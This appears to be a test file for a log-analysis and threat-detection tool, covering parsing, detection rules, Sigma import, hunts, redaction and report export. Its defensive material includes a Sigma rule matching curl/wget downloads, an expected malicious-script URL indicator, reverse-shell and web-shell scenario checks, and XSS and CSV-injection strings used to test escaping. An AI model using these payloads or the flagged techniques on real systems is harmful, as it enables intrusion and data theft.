  const hosts = verdicts => entityStats(events, findings, verdicts).filter(e => e.kind === 'host');
  assert.deepEqual(hosts({}).map(h => [h.key, h.risk]), [['east', 12], ['west', 5]]);
  const reviewed = hosts({ a: 'benign', b: 'confirmed' });
  assert.deepEqual(reviewed.map(h => [h.key, h.risk]), [['west', 5], ['east', 3]]);
  assert.deepEqual(reviewed[1].events, events.slice(0, 2));
  assert.deepEqual([...reviewed[1].findings], findings.slice(0, 2));
  for (const e of entityStats(events, findings, { a: 'benign', b: 'benign' }).filter(e => ['east', 'ops', '192.0.2.1'].includes(e.key))) {
    assert.equal(e.risk, 0);
    assert.equal(e.findings.size, 2);
    assert.equal(e.events.length, 2);
  }
  assert.deepEqual(hosts({ b: 'confirmed' }).map(h => [h.key, h.risk]), [['east', 12], ['west', 5]]);
});

test('custom rules', () => {
  const evs = parseLogs(SCENARIOS[0].text).events;
  const hits = customRule({ id: 'x', name: 'Root tries', query: 'user:=root cat:auth', groupBy: 'src', threshold: 1 }).run(evs);
  assert.equal(hits.length, 1); assert.equal(hits[0].key, '203.0.113.42');
  const f = runRules(evs, DEFAULTS, {}, [{ id: 'x', name: 'Root tries', query: 'user:=root', threshold: 1, severity: 4 }]).find(f => f.rule.custom);
  assert.equal(f.severity, 4);
});

test('redaction removes every address and account', () => {
  const text = SCENARIOS[0].text; const p = parseLogs(text); const fn = makeRedactor(p.events, p.lines); const out = fn(text);
  assert.doesNotMatch(out, /\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/);
  assert.doesNotMatch(out, /deploy|sysupdate/);
  assert.equal(fn('203.0.113.42'), fn('203.0.113.42'), 'pseudonyms are stable');
});

test('indicators skip findings marked benign', () => {
  const r = analyze(SCENARIOS[0].text);
  const all = extractIndicators(r.findings, {});
  assert.ok(all.urls.includes('http://198.51.100.200/x.sh')); assert.ok(all.files.includes('/tmp/.x')); assert.ok(all.accounts.includes('sysupdate'));
  const verdicts = Object.fromEntries(r.findings.map(f => [f.id, 'benign']));
  assert.equal(extractIndicators(r.findings, verdicts).addresses.length, 0);
});

test('indicator pages reveal every distinct value and clamp when findings change', () => {
  const evidence = Array.from({ length: 121 }, (_, i) => ({
    n: i + 1, src: '203.0.113.' + (i + 1), category: 'web', fields: { path: '/test', agent: 'TrainingAgent/' + i }
  }));
  const finding = { id: 'test', rule: { id: 'test' }, evidence };
  const all = extractIndicators([finding], {});
  for (const values of [all.addresses, all.agents]) {
    assert.equal(values.length, 121);
    assert.deepEqual([0, 1, 2].flatMap(p => pageIndicators(values, p).rows), values);
    assert.deepEqual([pageIndicators(values, 1).start, pageIndicators(values, 1).end], [50, 100]);
    assert.equal(pageIndicators(values, 999).rows.length, 21);
    assert.equal(pageIndicators(values, -1).index, 0);
  }
  assert.deepEqual(pageIndicators(extractIndicators([finding], { test: 'benign' }).addresses, 2).rows, []);
  assert.deepEqual(pageIndicators(['single'], 2), { count: 1, index: 0, start: 0, end: 1, rows: ['single'] });
});

test('finding evidence limits Events to exact physical line numbers across pages', () => {
  const events = Array.from({ length: 600 }, (_, i) => ({ n: i + 1, raw: i % 2 ? 'failed' : 'accepted' }));
  const finding = { evidence: [...events.filter(e => e.n % 2 === 0).reverse(), { n: 2 }, { n: 999 }] };
  const scoped = filterEvidenceEvents(events, finding);
  assert.deepEqual(scoped.map(e => e.n), Array.from({ length: 300 }, (_, i) => (i + 1) * 2));
  assert.equal(pageEvents(scoped, 0).rows.length, 250);
  assert.equal(pageEvents(scoped, 1).rows[0].n, 502);
  assert.equal(scoped.filter(compile('accepted')).length, 0);
  assert.deepEqual(filterEvidenceEvents(events, { evidence: [] }), []);
});

test('single finding evidence export includes every numbered original line and only its evidence', () => {
  const evidence = Array.from({ length: 75 }, (_, i) => ({ n: i * 2 + 3, raw: `log ${i} \t <tag> naïve "text"` }));
  const f = { evidence, title: 'unrelated title', notes: 'private note' };
  const rows = findingEvidenceText(f).split('\n');
  assert.equal(rows.length, 76, 'no 40/50-line preview cap');
  assert.deepEqual(rows.slice(0, -1), evidence.map(e => `L${e.n}\t${e.raw}`));
  assert.equal(rows.at(-1), '');
  assert.doesNotMatch(findingEvidenceText(f), /unrelated title|private note/);
  assert.equal(findingEvidenceText({ evidence: [] }), '');
});

test('reports render and JSON round-trips the log', () => {
  const r = analyze(SCENARIOS[0].text);
  const c = { name: 'T', cfg: DEFAULTS, ...r, verdicts: {}, notes: {}, caseNotes: '', log: SCENARIOS[0].text };
  assert.match(toMarkdown(c), /## Attack storylines/);
  const j = JSON.parse(toJSON(c)); assert.equal(j.tool, 'Signal'); assert.equal(j.log, SCENARIOS[0].text);
});

test('ip context', () => {
  assert.deepEqual(['10.1.2.3', '172.20.0.1', '8.8.8.8', '203.0.113.5', '127.0.0.1', '100.64.0.1'].map(ipContext), ['private', 'private', 'public', 'documentation', 'loopback', 'CGNAT']);
});

test('100k lines analyze in reasonable time', () => {
  const L = []; const base = Date.UTC(2026, 10, 30);
  for (let i = 0; i < 100000; i++) L.push(`${new Date(base + i * 700).toISOString()} h sshd[1]: ${i % 3 ? 'Failed' : 'Accepted'} password for u${i % 40} from 198.51.100.${i % 50} port 1 ssh2`);
  const t = performance.now(); const p = parseLogs(L.join('\n')); runRules(p.events, DEFAULTS);
  assert.ok(performance.now() - t < 5000, `took ${performance.now() - t} ms`);
});

import { checkCitations, clipAiText } from '../js/evidence.js';
test('AI citation checker labels each paragraph', () => {
  const lines = [{ n: 1, text: 'Failed password for deploy from ip-1' }, { n: 2, text: 'Accepted password for deploy from ip-1' }];
  const out = checkCitations('Header\n\nGuessing from ip-1 against deploy (L1).\n\nLogin from ip-1 as user-9 (L2).\n\nSomething at L44 happened here too.\n\nThis is a long uncited claim that the server is definitely compromised by attackers.', lines, ['deploy'], /\b(?:ip|user|host)-\d+\b/g);
  assert.deepEqual(out.map(c => c.status), ['heading', 'supported', 'partial', 'unknown-lines', 'uncited']);
  assert.deepEqual(out[2].missing, ['user-9']);
  assert.deepEqual(checkCitations('Range claim about deploy (L1-L2).', lines, ['deploy'])[0].refs, [1, 2]);
});

test('behavioral rules: new source and off-hours', () => {
  const text = ['2026-12-01T10:00:00Z h sshd[1]: Accepted publickey for ana from 10.0.0.5 port 1 ssh2',
    '2026-12-01T23:30:00Z h sshd[1]: Accepted password for ana from 203.0.113.80 port 1 ssh2',
    '2026-12-05T12:00:00Z h sudo: ana : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/id'].join('\n');
  const r = analyze(text);
  const ns = r.findings.find(f => f.rule.id === 'new-source'); assert.ok(ns); assert.equal(ns.confidence, 'medium');
  const oh = r.findings.find(f => f.rule.id === 'off-hours'); assert.equal(oh.evidence.length, 2, '23:30 login and Saturday sudo');
  assert.equal(runRules(parseLogs(text).events, { ...DEFAULTS, utcOffset: -8 }).find(f => f.rule.id === 'off-hours').evidence.length, 2);
});

import { compileSigma, parseYAML } from '../js/sigma.js';
test('Sigma import: YAML subset, modifiers, conditions, mapping', () => {
  const y = parseYAML('title: X # c\ntags:\n  - attack.t1110.001\n  - attack.credential_access\nlist: [a, "b c"]\nnested:\n  k: 1\n');
  assert.deepEqual(y, { title: 'X', tags: ['attack.t1110.001', 'attack.credential_access'], list: ['a', 'b c'], nested: { k: 1 } });
  const rule = `title: Download via sudo
level: high
tags:
  - attack.execution
  - attack.t1105
detection:
  selection:
    CommandLine|contains:
      - 'curl '
      - 'wget '
  filter:
    User: admin
  condition: selection and not filter
falsepositives:
  - Package installs`;
  const c = compileSigma(rule);
  assert.equal(c.meta.severity, 3); assert.equal(c.meta.technique, 'T1105'); assert.equal(c.meta.tactic, 'Execution');
  const evs = parseLogs(SCENARIOS[0].text).events;
  assert.deepEqual(evs.filter(c.match).map(e => e.user), ['deploy']);
  const web = compileSigma('title: env\ndetection:\n  a:\n    cs-uri-stem|endswith: /.env\n  b:\n    sc-status: 200\n  condition: 1 of a* or (a and b)');
  assert.equal(evs.filter(web.match).length, 1);
  const kw = compileSigma('title: k\ndetection:\n  keywords:\n    - zgrab\n  condition: keywords');
  assert.ok(evs.filter(kw.match).length > 5);
  assert.throws(() => compileSigma('title: t\ndetection:\n  s:\n    a: 1\n  condition: s | count() > 5'), /Aggregation/);
  assert.throws(() => compileSigma('title: t'), /detection/);
  const f = runRules(evs, DEFAULTS, {}, [{ id: 's1', sigma: rule }]).find(f => f.rule.sigma);
  assert.equal(f.severity, 3); assert.equal(f.rule.attack.id, 'T1105');
});

import { readFileSync, readdirSync } from 'node:fs';
test('import map versions every module and the stylesheet with one version', () => {
  const html = readFileSync(new URL('../index.html', import.meta.url), 'utf8');
  const map = JSON.parse(html.match(/<script type="importmap">(.*?)<\/script>/s)[1]).imports;
  const mods = readdirSync(new URL('../js/', import.meta.url)).filter(f => f.endsWith('.js'));
  const versions = new Set([...Object.values(map).map(u => u.split('?v=')[1]), html.match(/app\.css\?v=(\w+)/)[1]]);
  assert.deepEqual(Object.keys(map).sort(), mods.map(m => `./js/${m}`).sort(), 'every module is in the import map');
  assert.equal(versions.size, 1, 'one version string everywhere');
});

test('web shell scenario: shell, reverse shell, temp-dir execution', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'webshell').text);
  for (const id of ['web-shell', 'c2-port', 'risky-sudo', 'web-scan']) assert.ok(ids(r).includes(id), id);
  assert.match(r.findings.find(f => f.rule.id === 'web-shell').summary, /thumb\.php/);
  assert.ok(r.storylines[0].stages.includes('Persistence'));
});

test('stolen credentials scenario: JSON identity logs build a storyline', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'creds').text);
  for (const id of ['new-source', 'mfa-registered', 'sensitive-data', 'off-hours']) assert.ok(ids(r).includes(id), id);
  assert.ok(!ids(r).includes('account-change'), 'MFA is not double-counted');
  const s = r.storylines[0]; assert.equal(s.src, '203.0.113.155'); assert.deepEqual(s.stages, ['Initial Access', 'Persistence', 'Collection']);
  assert.ok(!r.storylines.some(x => x.src === '10.8.1.34'), 'the user\'s normal source is not part of the storyline');
});

import { buildBaseline, baselineReady } from '../js/rules.js';
test('baseline rules flag only what the known-good logs never show', () => {
  const s = SCENARIOS.find(x => x.id === 'breach');
  const base = buildBaseline(parseLogs(s.baseline).events);
  const f = runRules(parseLogs(s.text).events, { ...DEFAULTS, baseline: base });
  const login = f.find(x => x.rule.id === 'baseline-login');
  assert.ok(login && /192\.0\.2\.30/.test(login.summary), 'compares with the usual source');
  const cmds = f.find(x => x.rule.id === 'baseline-command');
  assert.ok(cmds && !/\/usr\/bin\/id\b/.test(cmds.summary), 'a program seen in baseline is not flagged');
  assert.ok(!runRules(parseLogs(s.text).events, DEFAULTS).some(x => x.rule.needsBaseline), 'no baseline, no baseline findings');
});

test('baseline comparisons require recognized examples of their own activity kind', () => {
  const login = ip => `2026-12-29T08:00:00Z host sshd[1]: Accepted password for sam from ${ip} port 40000 ssh2`;
  const cmd = path => `2026-12-29T08:00:01Z host sudo: sam : TTY=pts/1 ; PWD=/home/sam ; USER=root ; COMMAND=${path}`;
  const fw = ip => `2026-12-29T08:00:02Z host kernel: [UFW ALLOW] IN= OUT=eth0 SRC=10.0.0.5 DST=${ip} PROTO=TCP SPT=51000 DPT=443`;
  const current = [login('203.0.113.9'), cmd('/usr/bin/date'), fw('203.0.113.10')];
  const old = [login('192.0.2.8'), cmd('/usr/bin/id'), fw('192.0.2.9')];
  const ev = parseLogs(current.join('\n')).events;
  const check = baseline => {
    const b = buildBaseline(parseLogs(baseline).events);
    const findings = runRules(ev, {...DEFAULTS, baseline:b}).filter(f=>f.rule.needsBaseline);
    assert.deepEqual(findings.map(f=>f.rule.id), RULES.filter(r=>r.needsBaseline && baselineReady(r,b)).map(r=>r.id));
    return findings.map(f=>[f.rule.id, f.evidence.map(e=>e.n)]);
  };
  assert.deepEqual(check('unreadable fictional text'), []);
  assert.deepEqual(check(old[0]), [['baseline-login',[1]]]);
  assert.deepEqual(check(old[1]), [['baseline-command',[2]]]);
  assert.deepEqual(check(old[2]), [['baseline-egress',[3]]]);
  assert.deepEqual(check(old.join('\n')), [['baseline-login',[1]],['baseline-command',[2]],['baseline-egress',[3]]]);
  const same = buildBaseline(ev);
  assert.equal(runRules(ev,{...DEFAULTS,baseline:same}).filter(f=>f.rule.needsBaseline).length,0);
});

import { nearMisses } from '../js/rules.js';
test('near misses show what one notch lower would catch, and why', () => {
  const ev = parseLogs(SCENARIOS.find(s => s.id === 'creds').text).events;
  const found = runRules(ev, DEFAULTS);
  const near = nearMisses(ev, DEFAULTS, null, found);
  const hit = near.find(f => f.rule.id === 'success-after-fail');
  assert.ok(hit, 'attacker\'s 2 failures before success sit just below the threshold');
  assert.deepEqual(hit.near, [{ k: 'failThreshold', from: 3, to: 2 }]);
  assert.ok(!near.some(f => found.some(g => g.id === f.id)), 'never repeats a real finding');
});

test('near-miss evidence previews original lines without changing the candidate', () => {
  const events = parseLogs(SCENARIOS.find(s => s.id === 'creds').text).events;
  const found = runRules(events, DEFAULTS);
  const near = nearMisses(events, DEFAULTS, null, found);
  const hit = near.find(f => f.rule.id === 'success-after-fail');
  const lines = hit.evidence.slice();
  assert.deepEqual(evidencePreview(lines, 2), { rows: lines.slice(0, 2), remaining: lines.length - 2 });
  assert.deepEqual(evidencePreview([]), { rows: [], remaining: 0 });
  assert.deepEqual(hit.evidence, lines);
  assert.ok(!found.some(f => f.id === hit.id), 'reviewing evidence does not promote a near miss');
  assert.equal(DEFAULTS.failThreshold, 3);
});

test('near-miss event scope contains the full original proof and cannot expand after a recheck', () => {
  const events = Array.from({ length: 270 }, (_, i) => ({ n: i + 1, raw: 'record ' + i, user: i % 2 ? 'alice' : 'bob' }));
  const evidence = events.filter(e => e.n !== 10 && e.n !== 11);
  const candidate = { id: 'a', title: 'Near request burst', evidence };
  const old = [candidate, { id: 'b', title: 'Other near miss', evidence: [events[9], events[10]] }];
  const selection = nearMissEvidenceSelection(candidate, old);
  assert.ok(selection);
  assert.equal(nearMissEvidenceSelection({ evidence: [] }, old), null);
  assert.equal(nearMissEvidenceSelection({ ...candidate }, old), null);
  const scope = resolveNearMissEvidenceSelection(selection, old);
  assert.equal(scope.available, true);
  assert.deepEqual(selectEvents(events, '', null, scope).rows, evidence);
  assert.equal(pageEvents(selectEvents(events, '', null, scope).rows, 1).rows.length, 18);
  assert.deepEqual(selectEvents(events, 'user:=alice', null, scope).rows, evidence.filter(e => e.user === 'alice'));
  for (const after of [[{ ...candidate, evidence: [events[9]] }, old[1]], [old[1]], []]) {
    const stale = resolveNearMissEvidenceSelection(selection, after);
    assert.equal(stale.available, false);
    assert.deepEqual(selectEvents(events, '', null, stale).rows, [], 'stale proof is an empty scope, not all logs');
  }
  assert.equal(eventSourceFinding([], selection, null), null, 'near miss is not a finding');
});

import { mdToHtml, toHTML } from '../js/report.js';
test('printable HTML escapes evidence and renders the report structure', () => {
  const html = mdToHtml('# T\n\n| a | b |\n|---|---|\n| **x** | `y` |\n\n- one\n- two\n\n```\n<script>alert(1)</script>\n```');
  assert.match(html, /<h1>T<\/h1>/); assert.match(html, /<td><strong>x<\/strong><\/td><td><code>y<\/code><\/td>/);
  assert.match(html, /<ul><li>one<\/li><li>two<\/li><\/ul>/);
  assert.ok(!html.includes('<script>'), 'raw log content is escaped');
  const r = analyze(SCENARIOS[0].text);
  const doc = toHTML({ name: 'Case 7', findings: r.findings, storylines: r.storylines, events: r.events, lines: r.lines, unparsed: r.unparsed, verdicts: {}, notes: {}, caseNotes: '', cfg: DEFAULTS });
  assert.match(doc, /^<!DOCTYPE html>/); assert.match(doc, /<title>Case 7<\/title>/); assert.match(doc, /<h2>Attack storylines<\/h2>/);
});

test('printable reports finish and escape hash-prefixed analyst notes', () => {
  const notes = '#incident <img src=x onerror=alert(1)>\n#another-tag\n\n####### extra hashes\n\n##### Longer heading\n###### Small heading\n\n- Bullet\n> Quote\n\nFinal note';
  // Run this synchronous renderer in a bounded child: the original bug looped
  // forever, which an ordinary node:test timeout cannot interrupt.
  const moduleUrl = new URL('../js/report.js', import.meta.url).href;
  const html = execFileSync(process.execPath, ['--input-type=module', '-e',
    `import { mdToHtml } from ${JSON.stringify(moduleUrl)}; import { readFileSync } from 'node:fs'; process.stdout.write(mdToHtml(readFileSync(0, 'utf8')));`
  ], { input: notes, encoding: 'utf8', timeout: 10000 });
  assert.match(html, /<p>#incident &lt;img src=x onerror=alert\(1\)&gt; #another-tag<\/p>/);
  assert.match(html, /<p>####### extra hashes<\/p>/);
  assert.match(html, /<h5>Longer heading<\/h5>/);
  assert.match(html, /<h6>Small heading<\/h6>/);
  assert.match(html, /<ul><li>Bullet<\/li><\/ul>/);
  assert.match(html, /<blockquote>Quote<\/blockquote>/);
  assert.match(html, /<p>Final note<\/p>/);
  assert.ok(!html.includes('<img'));
  const r = analyze(SCENARIOS[0].text);
  const doc = toHTML({ name: 'Case 8', findings: r.findings, storylines: r.storylines, events: r.events, lines: r.lines, unparsed: r.unparsed, verdicts: {}, notes: {}, caseNotes: notes, cfg: DEFAULTS });
  assert.ok(doc.includes(html));
  assert.match(doc, /<h2>Coverage<\/h2>/);
});

test('100k dense lines analyze in well under a second', () => {
  const base = SCENARIOS.map(s => s.text).join('\n').split('\n'); const lines = [];
  while (lines.length < 100000) lines.push(...base);
  const t = performance.now(); const p = parseLogs(lines.slice(0, 100000).join('\n'), { syslogYear: 2026 }); runRules(p.events, DEFAULTS);
  assert.ok(performance.now() - t < 2500, `took ${Math.round(performance.now() - t)} ms`);
});

test('CloudTrail: leaked key, backdoor user, logging off, data taken, one storyline across two IPs', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'cloud').text);
  assert.equal(r.unparsed.length, 0);
  for (const id of ['cloud-enum', 'account-change', 'cloud-logging-off', 'sensitive-data']) assert.ok(ids(r).includes(id), id);
  const acct = r.findings.find(f => f.rule.id === 'account-change');
  assert.equal(acct.key, 'svc-backup2'); assert.match(acct.summary, /AdministratorAccess/); assert.match(acct.summary, /Made by dev-sam/);
  assert.equal(r.storylines.length, 1);
  const s = r.storylines[0];
  assert.equal(s.src, '198.51.100.77'); assert.deepEqual(s.also, ['203.0.113.9']); assert.equal(s.handoffs[0].via, 'svc-backup2');
  assert.deepEqual(s.stages, ['Discovery', 'Persistence', 'Defense Evasion', 'Collection']);
});

test('CloudTrail parser maps console logins and root', () => {
  const ok = parseLogs('{"eventTime":"2026-12-01T10:00:00Z","eventSource":"signin.amazonaws.com","eventName":"ConsoleLogin","sourceIPAddress":"198.51.100.5","userIdentity":{"type":"Root","arn":"arn:aws:iam::1:root"},"responseElements":{"ConsoleLogin":"Success"},"additionalEventData":{"MFAUsed":"No"}}').events[0];
  assert.equal(ok.type, 'Successful login'); assert.equal(ok.user, 'root'); assert.equal(ok.fields.mfa, 'No');
  const f = runRules([ok], DEFAULTS).find(x => x.rule.id === 'root-login');
  assert.ok(f && f.severity === 4, 'root without MFA is critical');
});

test('redaction catches addresses quoted outside the event list (baseline summaries)', () => {
  const s = SCENARIOS.find(x => x.id === 'breach');
  const base = parseLogs(s.baseline), main = parseLogs(s.text);
  const f = runRules(main.events, { ...DEFAULTS, baseline: buildBaseline(base.events) });
  const summary = f.find(x => x.rule.id === 'baseline-login').summary;
  assert.match(summary, /192\.0\.2\.30/);
  const onlyMain = makeRedactor(main.events, main.lines);
  assert.doesNotMatch(onlyMain(summary), /\d+\.\d+\.\d+\.\d+/, 'backstop pseudonymizes unknown IPv4');
  const both = makeRedactor([...main.events, ...base.events], [...main.lines, ...base.lines]);
  const red = both(summary); assert.doesNotMatch(red, /192\.0\.2\.30|deploy/);
  assert.equal(both.reverse(red), summary, 'reverse mapping restores it');
  assert.equal(onlyMain.reverse(onlyMain('seen 203.0.113.250')), 'seen 203.0.113.250', 'backstop pseudonyms reverse too');
});

import { HUNTS, runHunt, huntLeadMode, huntEvidenceSelection, resolveHuntEvidenceSelection } from '../js/hunts.js';
test('hunts: beacon timing, long tails, and every pivot query is valid', () => {
  const shell = parseLogs(SCENARIOS.find(s => s.id === 'webshell').text).events;
  const b = runHunt('beacons', shell).rows[0];
  assert.match(b.label, /10\.20\.0\.5 → 203\.0\.113\.200:4444/); assert.match(b.detail, /regularity 1\.00/);
  assert.equal(resolveHuntEvidenceSelection(huntEvidenceSelection('beacons', b), shell).evidence.length, b.n, 'exact scope shows all connections counted');
  const cloud = parseLogs(SCENARIOS.find(s => s.id === 'cloud').text).events;
  assert.ok(runHunt('rare-api', cloud).rows.some(r => /dev-sam · iam:CreateUser/.test(r.label)));
  for (const s of SCENARIOS) { const ev = parseLogs(s.text, { syslogYear: 2026 }).events;
    for (const h of HUNTS) for (const r of h.run(ev).rows) {
      assert.ok(r.evidence.length > 0, `${s.id}/${h.id} has supporting lines`);
      assert.deepEqual(resolveHuntEvidenceSelection(huntEvidenceSelection(h.id, r), ev).evidence.map(e => e.n), r.evidence.map(e => e.n));
      assert.ok(r.evidence.length >= r.n, `${s.id}/${h.id} has at least as many event records as the displayed count`);
    }
  }
});

test('beacon hunt keeps clock groups apart and exposes only exact supporting outbound records', () => {
  const clock = (group, ms) => ({ time: ms, clock: group === 'abs' ? 'abs' : 'local', label: group === 'yearless' ? 'no year or zone' : group === 'dated-local' ? 'no zone' : 'UTC' });
  const conn = (n, group, ms, extra = {}) => ({ n, raw: 'fictional line ' + n, src: '10.0.0.5', time: clock(group, ms), type: 'Firewall allow', fields: { dst: '192.0.2.8', dport: 443 }, ...extra });
  const mixed = [conn(1,'abs',1000),conn(2,'abs',2000),conn(3,'dated-local',3000),conn(4,'yearless',4000)];
  assert.deepEqual(runHunt('beacons', mixed).rows, [], 'four records across mixed clocks do not form one timing group');
  const utc = Array.from({length:4},(_,i)=>conn(10+i,'abs',1000+i*1000));
  const local = Array.from({length:4},(_,i)=>conn(20+i,'dated-local',1200+i*1000));
  const yearless = Array.from({length:4},(_,i)=>conn(30+i,'yearless',1000+i*2000));
  const extra = [
    conn(40,'abs',5000,{type:'Firewall deny'}),
    conn(41,'abs',6000,{fields:{dst:'192.0.2.8',dport:443,inbound:true}}),
    conn(42,'abs',7000,{fields:{dst:'192.0.2.8',dport:80}}),
    conn(43,'abs',8000,{time:undefined}),
    conn(44,'abs',9000,{src:undefined}),
  ];
  const evs = [...utc,...local,...yearless,...extra];
  const rows=runHunt('beacons',evs).rows;
  assert.equal(rows.length,3);
  const exact=rows.find(r=>r.detail.includes('UTC'));
  assert.match(exact.detail,/4 connections · UTC/);
  assert.equal(exact.n,4);
  assert.ok(rows.some(r=>r.detail.includes('Local · no zone')));
  assert.ok(rows.some(r=>r.detail.includes('Local · no year or zone')));
  assert.equal(new Set(rows.map(r=>r.key)).size,3);
  const scope=huntEvidenceSelection('beacons',exact);
  assert.deepEqual(selectEvents(evs,'',null,resolveHuntEvidenceSelection(scope,evs)).rows.map(e=>e.n),[10,11,12,13]);
  const changed=[{...utc[0],raw:'different physical line'},{...utc[1],time:clock('dated-local',2000)},utc[2],utc[3],conn(99,'abs',5000)];
  assert.deepEqual(resolveHuntEvidenceSelection(scope,changed).evidence.map(e=>e.n),[12,13]);
  assert.deepEqual(resolveHuntEvidenceSelection(scope,[]).evidence,[]);
  const raw = (n, incoming, denied = false) => `2026-12-29T00:00:0${n}Z test kernel: [UFW ${denied ? 'BLOCK' : 'ALLOW'}] IN=${incoming ? 'eth0' : ''} OUT=${incoming ? '' : 'eth0'} SRC=10.0.0.5 DST=192.0.2.8 PROTO=TCP SPT=51000 DPT=443`;
  const parsed = parseLogs([raw(1,false),raw(2,false),raw(3,false),raw(4,false),raw(5,true),raw(6,false,true)].join('\n'));
  assert.equal(parsed.events.length,6);
  const parsedRow=runHunt('beacons',parsed.events).rows[0];
  assert.equal(parsedRow.n,4);
  assert.deepEqual(resolveHuntEvidenceSelection(huntEvidenceSelection('beacons',parsedRow),parsed.events).evidence.map(e=>e.n),[1,2,3,4]);
});

test('every guided hunt opens its original exact lead records, not approximate query matches', () => {
  const row = (n, fields = {}, more = {}) => ({ n, raw: 'fictional ' + n, fields, ...more });
  const when = (time, clock = 'abs') => ({ time, clock, label: clock === 'abs' ? 'UTC' : 'no zone' });
  const proof = (id, evs, label, expected, n = expected.length) => {
    const lead = runHunt(id, evs).rows.find(r => r.label === label);
    assert.ok(lead, id + ': ' + label);
    assert.equal(lead.n, n);
    assert.deepEqual(lead.evidence.map(e => e.n), expected);
    const scope = huntEvidenceSelection(id, lead);
    assert.deepEqual(selectEvents(evs, '', null, resolveHuntEvidenceSelection(scope, evs)).rows.map(e => e.n), expected);
    const changed = evs.map(e => e.n === expected[0] ? {...e, raw: 'changed physical line'} : e);
    assert.deepEqual(resolveHuntEvidenceSelection(scope, [...changed, {...evs.find(e => e.n === expected[0]), n: 999}]).evidence.map(e => e.n), expected.slice(1));
    const reinterpreted = evs.map(e => e.n === expected[0] ? {...e, type: 'Other event'} : e);
    assert.deepEqual(resolveHuntEvidenceSelection(scope, reinterpreted).evidence.map(e => e.n), expected.slice(1));
  };
  proof('rare-agents', [row(1,{agent:'Agent "A"'}),row(2,{agent:'Agent "A" extra'}),row(3,{agent:'agent "a"'}),row(4,{agent:'Agent "A"'})], 'Agent "A"', [1,4]);
  const login = (n,user,src,type='Successful login') => row(n,{}, {user,src,type,category:'auth'});
  proof('many-sources', [login(1,'Casey','192.0.2.1'),login(2,'Casey','192.0.2.2'),login(3,'Casey','192.0.2.1'),login(4,'casey','192.0.2.3'),login(5,'Casey','192.0.2.4','Failed login'),login(6,'Casey',undefined)], 'Casey', [1,2,3],2);
  proof('wide-sources', [login(1,'A','2001:db8:AB::1'),login(2,'B','2001:db8:AB::1'),login(3,'C','2001:db8:AB::1','Failed login'),login(4,'D','2001:db8:ab::1'),row(5,{}, {user:'D',src:'2001:db8:AB::1',category:'web'}),login(6,undefined,'2001:db8:AB::1')], '2001:db8:AB::1', [1,2,3]);
  proof('rare-commands', [row(1,{command:'/bin/tool arg'}),row(2,{command:'/bin/toolbox arg'}),row(3,{command:'echo /bin/tool'}),row(4,{command:'/bin/tool other'})], '/bin/tool', [1,4]);
  proof('downloads', [row(1,{command:'curl https://example.test/file'}),row(2,{path:'/test?name=curl'}),row(3,{}, {raw:'curl only in unrelated raw text'}),row(4,{command:'echo other',path:'/curl'})], 'curl', [1,2]);
  const cloud = (n,user,service,action) => row(n,{service,action},{user});
  const api = [cloud(1,'A|B','svc:x','read:thing'),cloud(2,'A','B|svc:x','read:thing'),cloud(3,'A|B','other','read:thing'),cloud(4,'a|b','svc:x','read:thing'),cloud(5,'A|B','svc:x','read'),cloud(6,undefined,'svc:x','read:thing'),cloud(7,'A|B','repeat','x'),cloud(8,'A|B','repeat','x')];
  // Two tuples can have the same visible punctuation, but they remain unique leads.
  const apiRows=runHunt('rare-api',api).rows;
  assert.equal(apiRows.length,5);
  assert.equal(new Set(apiRows.map(r=>r.key)).size,5);
  assert.deepEqual(apiRows.map(r=>resolveHuntEvidenceSelection(huntEvidenceSelection('rare-api',r),api).evidence[0].n),[1,2,3,4,5]);
  const quiet = [row(1,{}, {host:'HOST',time:when(0),type:'Routine message'}),row(2,{}, {host:'HOST',time:when(1000),type:'Routine message'}),row(3,{}, {host:'host',time:when(9000),type:'Routine message'}),row(4,{}, {host:'HOST',time:when(7000,'local'),type:'Routine message'}),row(5,{}, {host:'HOST',type:'Routine message'}),row(6,{}, {host:'other',time:when(10000),type:'Routine message'})];
  proof('quiet-hosts',quiet,'HOST',[1,2]);
});

test('Kubernetes audit: exec, privileged pod, cluster-admin binding, secrets, one storyline', () => {
  const r = analyze(SCENARIOS.find(s => s.id === 'k8s').text);
  assert.equal(r.unparsed.length, 0);
  for (const id of ['cloud-enum', 'k8s-exec', 'k8s-priv-pod', 'account-change', 'sensitive-data']) assert.ok(ids(r).includes(id), id);
  assert.match(r.findings.find(f => f.rule.id === 'k8s-priv-pod').summary, /hostPath \//);
  const exec = r.findings.find(f => f.rule.id === 'k8s-exec' && /ci:builder/.test(f.title));
  assert.match(exec.summary, /serviceaccount\/token/); assert.equal(exec.severity, 3, 'token theft boosts severity');
  assert.match(r.findings.find(f => f.rule.id === 'account-change').summary, /cluster-admin/);
  assert.equal(r.storylines.length, 1);
  assert.deepEqual(r.storylines[0].stages, ['Discovery', 'Execution', 'Privilege Escalation', 'Persistence', 'Collection']);
  assert.deepEqual(r.storylines[0].also, ['203.0.113.77']);
});

import { toCSV, csvCell } from '../js/report.js';
test('CSV timeline: one row per event, findings attached, formulas defused, redaction applied', () => {
  assert.equal(csvCell('=HYPERLINK("x")'), `"'=HYPERLINK(""x"")"`);
  assert.equal(csvCell('-cmd'), "'-cmd"); assert.equal(csvCell('a,b'), '"a,b"'); assert.equal(csvCell('plain'), 'plain');
  const r = analyze(SCENARIOS[0].text);
  const c = { findings: r.findings, events: r.events, verdicts: { [r.findings[0].id]: 'confirmed' } };
  const csv = toCSV(c);
  const rows = csv.trim().split('\r\n');
  assert.equal(rows.length, r.events.length + 1);
  assert.ok(csv.startsWith('\ufeffline,time_utc,'), 'BOM so Excel reads UTF-8');
  assert.ok(rows.some(x => x.includes('confirmed') && x.includes('critical')));
  const red = makeRedactor(r.events, r.lines);
  assert.doesNotMatch(toCSV(c, red), /203\.0\.113\.42|\bdeploy\b/);
});

test('Filtered CSV selects every matching evidence line across pages, not the whole case', () => {
  const start = Date.UTC(2026, 11, 23, 7);
  const events = Array.from({ length: 305 }, (_, i) => ({
    n: i + 1, raw: i === 303 ? 'unrelated' : '=private event', user: i === 302 ? 'other' : 'deploy', src: '203.0.113.42',
    time: { clock: i === 301 ? 'local' : 'abs', time: start + i * 1000 }, type: 'Failed login'
  }));
